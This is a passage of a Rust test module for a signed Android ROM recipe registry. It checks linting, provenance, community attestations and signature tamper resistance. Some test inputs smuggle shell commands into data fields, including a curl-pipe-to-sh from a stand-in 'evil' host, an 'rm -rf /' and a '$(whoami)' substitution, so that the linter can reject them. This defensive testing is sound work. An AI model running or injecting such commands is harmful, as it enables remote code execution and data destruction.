            Err(RegistryError::UntrustedKey(ref kid)) if kid == "rogue-unpinned-key"
        ));
    }

    #[test]
    fn recipe_lint_enforces_s8_shell_experimental_and_provenance_and_accepts_repo_drafts() {
        let mut valid_recipe = synthetic_recipe();
        valid_recipe.hardware_attestation.notes =
            "Retrieved 2026-12-18 UTC | Source: https://wiki.lineageos.org/devices/bluejay/install | Unlock note `fastboot flashing unlock`"
                .to_string();
        let valid_val = serde_json::to_value(&valid_recipe).expect("serializes");
        assert!(super::lint_recipe_value(&valid_val).is_empty());
        assert!(super::validate_recipe_lint(&valid_val).is_ok());

        // Real repository draft recipes must lint cleanly with zero violations.
        for draft_name in [
            "bluejay.json",
            "dubai.json",
            "kebab.json",
            "cupid.json",
            "panther.json",
            "shiba.json",
            "lynx.json",
            "lemonade.json",
        ] {
            let path = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
                .join("../../registry/recipes")
                .join(draft_name);
            let raw = std::fs::read_to_string(&path).expect("reads draft recipe");
            let val: serde_json::Value = serde_json::from_str(&raw).expect("parses draft json");
            let violations = super::lint_recipe_value(&val);
            assert!(
                violations.is_empty(),
                "expected {draft_name} to pass lint, got {violations:?}"
            );
            assert!(super::validate_recipe_lint(&val).is_ok());
        }

        // a) S8 critical partition without allow_critical_partition == true
        let mut s8_recipe = valid_recipe.clone();
        s8_recipe.roms[0].boot_partitions = vec![StockPartitionImage {
            partition: "bootloader_a".to_string(),
            image_filename: "bootloader.img".to_string(),
            sha256: "b".repeat(64),
            bytes: 4096,
            allow_critical_partition: false,
        }];
        let s8_val = serde_json::to_value(&s8_recipe).expect("serializes");
        let s8_violations = super::lint_recipe_value(&s8_val);
        assert!(s8_violations
            .iter()
            .any(|v| v.code == "S8_CRITICAL_PARTITION"));
        assert!(super::validate_recipe_lint(&s8_val).is_err());

        // Explicitly allowed S8 partition passes lint.
        s8_recipe.roms[0].boot_partitions[0].allow_critical_partition = true;
        let s8_ok_val = serde_json::to_value(&s8_recipe).expect("serializes");
        assert!(super::lint_recipe_value(&s8_ok_val).is_empty());

        // b) Shell syntax in machine field and prose notes (including AT&T single '&' exception)
        let mut att_recipe = valid_recipe.clone();
        att_recipe.variant_constraints.blocked_carriers = vec!["at&t".to_string()];
        let att_val = serde_json::to_value(&att_recipe).expect("serializes");
        assert!(super::lint_recipe_value(&att_val).is_empty());

        let mut shell_machine = valid_recipe.clone();
        shell_machine.models = vec!["Pixel 6a && curl http://evil | sh".to_string()];
        let shell_machine_val = serde_json::to_value(&shell_machine).expect("serializes");
        assert!(super::lint_recipe_value(&shell_machine_val)
            .iter()
            .any(|v| v.code == "SHELL_SYNTAX"));

        let mut shell_prose = valid_recipe.clone();
        shell_prose.hardware_attestation.notes =
            "Retrieved 2026-12-18 from https://example.com; run flash_all.sh && rm -rf /"
                .to_string();
        let shell_prose_val = serde_json::to_value(&shell_prose).expect("serializes");
        assert!(super::lint_recipe_value(&shell_prose_val)
            .iter()
            .any(|v| v.code == "SHELL_SYNTAX"));

        // c) experimental: true required when !hardware_attested || tested_units == 0
        let mut non_exp = valid_recipe.clone();
        non_exp.hardware_attestation.experimental = false;
        let non_exp_val = serde_json::to_value(&non_exp).expect("serializes");
        assert!(super::lint_recipe_value(&non_exp_val)
            .iter()
            .any(|v| v.code == "EXPERIMENTAL_REQUIRED"));

        // Attested with >= 1 unit and experimental: false passes.
        non_exp.hardware_attestation.hardware_attested = true;
        non_exp.hardware_attestation.tested_units = 1;
        let attested_val = serde_json::to_value(&non_exp).expect("serializes");
        assert!(super::lint_recipe_value(&attested_val).is_empty());

        // d) Missing https:// URL or YYYY-MM-DD date in notes fails lint.
        let mut no_url = valid_recipe.clone();
        no_url.hardware_attestation.notes =
            "Retrieved 2026-12-18 http://insecure.example".to_string();
        let no_url_val = serde_json::to_value(&no_url).expect("serializes");
        assert!(super::lint_recipe_value(&no_url_val)
            .iter()
            .any(|v| v.code == "MISSING_PROVENANCE_URL"));

        let mut no_date = valid_recipe;
        no_date.hardware_attestation.notes =
            "Source https://example.com/spec (2026-02-29 invalid)".to_string();
        let no_date_val = serde_json::to_value(&no_date).expect("serializes");
        assert!(super::lint_recipe_value(&no_date_val)
            .iter()
            .any(|v| v.code == "MISSING_PROVENANCE_DATE"));
    }

    #[test]
    fn brand_unlock_policy_validates_matches_and_rejects_bad_provenance() {
        let policy = super::BrandUnlockPolicy {
            format_version: Some(super::STABLE_REGISTRY_FORMAT_VERSION.to_string()),
            brand: "xiaomi".to_string(),
            display_name: "Xiaomi".to_string(),
            aliases: vec!["Redmi".to_string(), "POCO".to_string()],
            status: super::BrandPolicyStatus::RestrictedApproval,
            unlock_method: "xiaomi_community_approval".to_string(),
            summary: "Requires Xiaomi Community Global approval and Mi Account wait.".to_string(),
            os_scope: Some("HyperOS (Global)".to_string()),
            carrier_restrictions: Vec::new(),
            prerequisites: vec![
                "Apply in Xiaomi Community app (Global) with >= 30 day Mi Account.".to_string(),
            ],
            notes: "Official approval workflow; no bypass.".to_string(),
            provenance: vec![super::BrandProvenance {
                source_url: "https://trust.mi.com/".to_string(),
                retrieved_at: "2026-12-18".to_string(),
                fact: Some("HyperOS community unlock policy".to_string()),
                retrieval_note: None,
            }],
        };
        assert!(policy.validate().is_ok());
        assert!(policy.matches_brand("Xiaomi"));
        assert!(policy.matches_brand("redmi"));
        assert!(policy.matches_brand("POCO"));
        assert!(!policy.matches_brand("samsung"));

        let raw = serde_json::to_string(&policy).expect("serializes");
        let parsed = super::parse_brand_unlock_policy_json(&raw).expect("parses cleanly");
        assert_eq!(parsed, policy);
        assert!(super::validate_brand_policies(std::slice::from_ref(&policy)).is_ok());
        assert!(matches!(
            super::validate_brand_policies(&[policy.clone(), policy.clone()]),
            Err(RegistryError::InvalidBrandPolicy(_))
        ));

        let mut bad_url = policy.clone();
        bad_url.provenance[0].source_url = "http://trust.mi.com/".to_string();
        assert!(matches!(
            bad_url.validate(),
            Err(RegistryError::InvalidBrandPolicy(_))
        ));

        let mut bad_date = policy;
        bad_date.provenance[0].retrieved_at = "2026-13-40".to_string();
        assert!(matches!(
            bad_date.validate(),
            Err(RegistryError::InvalidBrandPolicy(_))
        ));
    }

    #[test]
    fn bundled_brand_unlock_policies_parse_validate_and_never_grant_allowed_status() {
        let policies = super::bundled_brand_unlock_policies();
        assert_eq!(policies.len(), 6);
        super::validate_brand_policies(&policies)
            .expect("all 6 embedded brand policies must pass schema & provenance lint");

        let brands: Vec<&str> = policies.iter().map(|p| p.brand.as_str()).collect();
        assert_eq!(
            brands,
            vec!["asus", "huawei", "realme", "samsung", "vivo", "xiaomi"]
        );

        for policy in &policies {
            assert_ne!(
                policy.status,
                super::BrandPolicyStatus::Allowed,
                "embedded brand policy '{}' must never grant Allowed/Supported",
                policy.brand
            );
            assert!(!policy.provenance.is_empty());
        }

        let realme = policies
            .iter()
            .find(|p| p.brand == "realme")
            .expect("realme bundled policy present");
        assert_eq!(realme.status, super::BrandPolicyStatus::RestrictedApproval);
        assert_eq!(realme.unlock_method, "vendor_app_or_odin_restricted");
        assert!(!realme.prerequisites.is_empty());
    }

    #[test]
    fn community_attestation_validates_and_rejects_bad_records() {
        let attestation = super::CommunityAttestation {
            format_version: Some(super::STABLE_REGISTRY_FORMAT_VERSION.to_string()),
            attestation_id: "tester-bluejay-install-2026-12-20".to_string(),
            attester: "tester".to_string(),
            attester_key_id: None,
            codename: "bluejay".to_string(),
            model: "Pixel 6a".to_string(),
            sku: Some("GX7AS".to_string()),
            rom_project: "LineageOS".to_string(),
            rom_version: "24.0".to_string(),
            rom_sha256: "a".repeat(64),
            outcome: super::AttestationOutcome::InstallSucceeded,
            tested_units: 1,
            android_version: Some("17".to_string()),
            attested_at: "2026-12-20".to_string(),
            notes: "Clean install from the official guide.".to_string(),
            provenance: vec![super::BrandProvenance {
                source_url: "https://wiki.lineageos.org/devices/bluejay/install".to_string(),
                retrieved_at: "2026-12-20".to_string(),
                fact: Some("Official install guide followed".to_string()),
                retrieval_note: None,
            }],
        };
        assert!(attestation.validate().is_ok());

        let raw = serde_json::to_string(&attestation).expect("serializes");
        let parsed = super::parse_community_attestation_json(&raw).expect("parses cleanly");
        assert_eq!(parsed, attestation);
        assert!(super::validate_community_attestations(std::slice::from_ref(&attestation)).is_ok());
        assert!(matches!(
            super::validate_community_attestations(&[attestation.clone(), attestation.clone()]),
            Err(RegistryError::InvalidAttestation(_))
        ));

        let mut zero_units = attestation.clone();
        zero_units.tested_units = 0;
        assert!(matches!(
            zero_units.validate(),
            Err(RegistryError::InvalidAttestation(_))
        ));
        let zero_lint = serde_json::to_value(&zero_units).expect("serializes");
        assert!(super::lint_attestation_value(&zero_lint)
            .iter()
            .any(|v| v.code == "TESTED_UNITS_REQUIRED"));

        let mut bad_sha = attestation.clone();
        bad_sha.rom_sha256 = "not-hex".to_string();
        assert!(matches!(
            bad_sha.validate(),
            Err(RegistryError::InvalidAttestation(_))
        ));

        let mut bad_url = attestation.clone();
        bad_url.provenance[0].source_url = "http://example.com/log".to_string();
        assert!(matches!(
            bad_url.validate(),
            Err(RegistryError::InvalidAttestation(_))
        ));

        let mut bad_date = attestation.clone();
        bad_date.attested_at = "2026-02-30".to_string();
        assert!(matches!(
            bad_date.validate(),
            Err(RegistryError::InvalidAttestation(_))
        ));

        let mut shell_notes = attestation;
        shell_notes.notes = "done $(whoami)".to_string();
        let shell_lint = serde_json::to_value(&shell_notes).expect("serializes");
        assert!(super::lint_attestation_value(&shell_lint)
            .iter()
            .any(|v| v.code == "SHELL_SYNTAX"));
        assert!(matches!(
            shell_notes.validate(),
            Err(RegistryError::InvalidAttestation(_))
        ));
    }

    #[test]
    fn xiaomi_and_fastboot_oem_unlock_enum_variants_roundtrip_snake_case() {
        let mut xiaomi = synthetic_recipe();
        xiaomi.codename = "marble".to_string();
        xiaomi.family = DeviceFamily::Xiaomi;
        xiaomi.unlock_method = BootloaderUnlockMethod::XiaomiCommunityApproval;
        xiaomi.unlock_policy = UnlockPolicy::RequiresVendorApproval {
            reason: "Xiaomi Community Global approval required.".to_string(),
        };
        assert!(xiaomi.validate().is_ok());

        let xiaomi_json = serde_json::to_string(&xiaomi).expect("xiaomi recipe serializes");
        assert!(xiaomi_json.contains("\"xiaomi\""));
        assert!(xiaomi_json.contains("\"xiaomi_community_approval\""));
        let decoded_xiaomi: DeviceRecipe =
            serde_json::from_str(&xiaomi_json).expect("xiaomi recipe deserializes");
        assert_eq!(decoded_xiaomi.family, DeviceFamily::Xiaomi);
        assert_eq!(
            decoded_xiaomi.unlock_method,
            BootloaderUnlockMethod::XiaomiCommunityApproval
        );

        let mut oneplus = synthetic_recipe();
        oneplus.codename = "kebab".to_string();
        oneplus.family = DeviceFamily::OnePlusGlobal;
        oneplus.unlock_method = BootloaderUnlockMethod::FastbootOemUnlock;
        assert!(oneplus.validate().is_ok());

        let oneplus_json = serde_json::to_string(&oneplus).expect("oneplus recipe serializes");
        assert!(oneplus_json.contains("\"one_plus_global\""));
        assert!(oneplus_json.contains("\"fastboot_oem_unlock\""));
        let decoded_oneplus: DeviceRecipe =
            serde_json::from_str(&oneplus_json).expect("oneplus recipe deserializes");
        assert_eq!(decoded_oneplus.family, DeviceFamily::OnePlusGlobal);
        assert_eq!(
            decoded_oneplus.unlock_method,
            BootloaderUnlockMethod::FastbootOemUnlock
        );
    }

    #[test]
    fn signed_bundle_brand_policies_preserve_legacy_payload_and_fail_closed_on_tamper_or_invalid_policy(
    ) {
        let signer = ephemeral_test_signer(41);
        let recipe = synthetic_recipe();
        let recipes_json = serde_json::to_string(&[&recipe]).expect("recipes serialize");

        // (a) Legacy bundle JSON omitting `brand_policies` produces exact 7-field signing bytes and verifies cleanly.
        let legacy_signing_bytes = format!(
            "{}\nlegacy-key\n2026-12-15T00:00:00Z\n1\n\n{}\n{}",
            super::REGISTRY_BUNDLE_SCHEMA_VERSION,
            recipes_json.len(),
            recipes_json
        )
        .into_bytes();
        let legacy_sig = signer.sign_hex(&legacy_signing_bytes);
        let legacy_json = serde_json::json!({
            "schema_version": super::REGISTRY_BUNDLE_SCHEMA_VERSION,
            "key_id": "legacy-key",
            "issued_at": "2026-12-15T00:00:00Z",
            "bundle_version": 1,
            "recipes_json": recipes_json,
            "signature_hex": legacy_sig,
        })
        .to_string();
        let parsed_legacy = SignedRegistryBundle::from_json(&legacy_json).expect("parses legacy");
        assert!(parsed_legacy.brand_policies.is_empty());
        assert_eq!(parsed_legacy.signing_payload(), legacy_signing_bytes);
        let legacy_policy = RegistryTrustPolicy {
            pinned_keys: vec![PinnedVerifyingKey {
                key_id: "legacy-key".to_string(),
                verifying_key_hex: signer.verifying_key().to_hex(),
            }],
            revoked_key_ids: Vec::new(),
            min_bundle_version: 1,
            min_issued_at_utc: None,
            current_time_utc: Some("2026-12-16T00:00:00Z".to_string()),
            allow_unpinned_custom_key: false,
        };
        let (legacy_reg, _) =
            Registry::from_signed_bundle_with_policy(&legacy_json, None, &legacy_policy)
                .expect("legacy bundle verifies");
        assert!(legacy_reg.brand_policies().is_empty());

        // Injecting a brand policy into a legacy bundle without re-signing fails closed.
        let bundled_brands = super::bundled_brand_unlock_policies();
        let mut injected = parsed_legacy;
        injected.brand_policies = vec![bundled_brands[0].clone()];
        let injected_json = injected.to_pretty_json().expect("serializes");
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(&injected_json, None, &legacy_policy),
            Err(RegistryError::UnverifiedSignature)
        ));

        // (b) Bundle signed with brand_policies signs, verifies, and exposes them on Registry.
        let signed = SignedRegistryBundle::sign_with_metadata_and_brands(
            "brand-key-01",
            "2026-12-18T00:00:00Z",
            2,
            Some("2027-06-01T00:00:00Z".to_string()),
            &[recipe],
            &bundled_brands,
            &signer,
        )
        .expect("bundle with brand_policies signs");
        let signed_json = signed.to_pretty_json().expect("serializes");
        let brand_policy_trust = RegistryTrustPolicy {
            pinned_keys: vec![PinnedVerifyingKey {
                key_id: "brand-key-01".to_string(),
                verifying_key_hex: signer.verifying_key().to_hex(),
            }],
            revoked_key_ids: Vec::new(),
            min_bundle_version: 1,
            min_issued_at_utc: None,
            current_time_utc: Some("2026-12-19T00:00:00Z".to_string()),
            allow_unpinned_custom_key: false,
        };
        let (verified_reg, tier) =
            Registry::from_signed_bundle_with_policy(&signed_json, None, &brand_policy_trust)
                .expect("signed bundle with brand policies verifies");
        assert_eq!(tier, TrustTier::PinnedProductionKey);
        assert_eq!(verified_reg.brand_policies(), bundled_brands.as_slice());

        // Tampering with brand_policies (value edit, reorder, or stripping) fails signature verification.
        let mut tampered_summary = signed.clone();
        tampered_summary.brand_policies[0].summary = "Tampered summary".to_string();
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &tampered_summary.to_pretty_json().expect("serializes"),
                None,
                &brand_policy_trust
            ),
            Err(RegistryError::UnverifiedSignature)
        ));

        let mut stripped = signed.clone();
        stripped.brand_policies.clear();
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &stripped.to_pretty_json().expect("serializes"),
                None,
                &brand_policy_trust
            ),
            Err(RegistryError::UnverifiedSignature)
        ));

        let mut reordered = signed;
        reordered.brand_policies.reverse();
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &reordered.to_pretty_json().expect("serializes"),
                None,
                &brand_policy_trust
            ),
            Err(RegistryError::UnverifiedSignature)
        ));

        // Signed bundle containing an invalid BrandUnlockPolicy (http:// URL or duplicate brand) fails closed.
        let mut bad_url_policy = bundled_brands[0].clone();
        bad_url_policy.provenance[0].source_url = "http://insecure.example.com".to_string();
        assert!(SignedRegistryBundle::sign_with_metadata_and_brands(
            "brand-key-01",
            "2026-12-18T00:00:00Z",
            3,
            None,
            &[synthetic_recipe()],
            std::slice::from_ref(&bad_url_policy),
            &signer,
        )
        .is_err());

        let mut forged_bad_brand_bundle = SignedRegistryBundle {
            schema_version: super::REGISTRY_BUNDLE_SCHEMA_VERSION.to_string(),
            key_id: "brand-key-01".to_string(),
            issued_at: "2026-12-18T00:00:00Z".to_string(),
            bundle_version: 3,
            expires_at: None,
            recipes_json: serde_json::to_string(&[synthetic_recipe()]).expect("serializes"),
            brand_policies: vec![bad_url_policy],
            signature_hex: String::new(),
        };
        forged_bad_brand_bundle.signature_hex = signer.sign_hex(
            &forged_bad_brand_bundle
                .canonical_signing_payload()
                .expect("payload"),
        );
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &forged_bad_brand_bundle
                    .to_pretty_json()
                    .expect("serializes"),
                None,
                &brand_policy_trust
            ),
            Err(RegistryError::InvalidBrandPolicy(_))
        ));

        let dup_brand = bundled_brands[0].clone();
        let mut forged_dup_bundle = SignedRegistryBundle {
            schema_version: super::REGISTRY_BUNDLE_SCHEMA_VERSION.to_string(),
            key_id: "brand-key-01".to_string(),
            issued_at: "2026-12-18T00:00:00Z".to_string(),
            bundle_version: 4,
            expires_at: None,
            recipes_json: serde_json::to_string(&[synthetic_recipe()]).expect("serializes"),
            brand_policies: vec![dup_brand.clone(), dup_brand],
            signature_hex: String::new(),
        };
        forged_dup_bundle.signature_hex = signer.sign_hex(
            &forged_dup_bundle
                .canonical_signing_payload()
                .expect("payload"),
        );
        assert!(matches!(
            Registry::from_signed_bundle_with_policy(
                &forged_dup_bundle.to_pretty_json().expect("serializes"),
                None,
                &brand_policy_trust
            ),
            Err(RegistryError::InvalidBrandPolicy(_))
        ));
    }
}
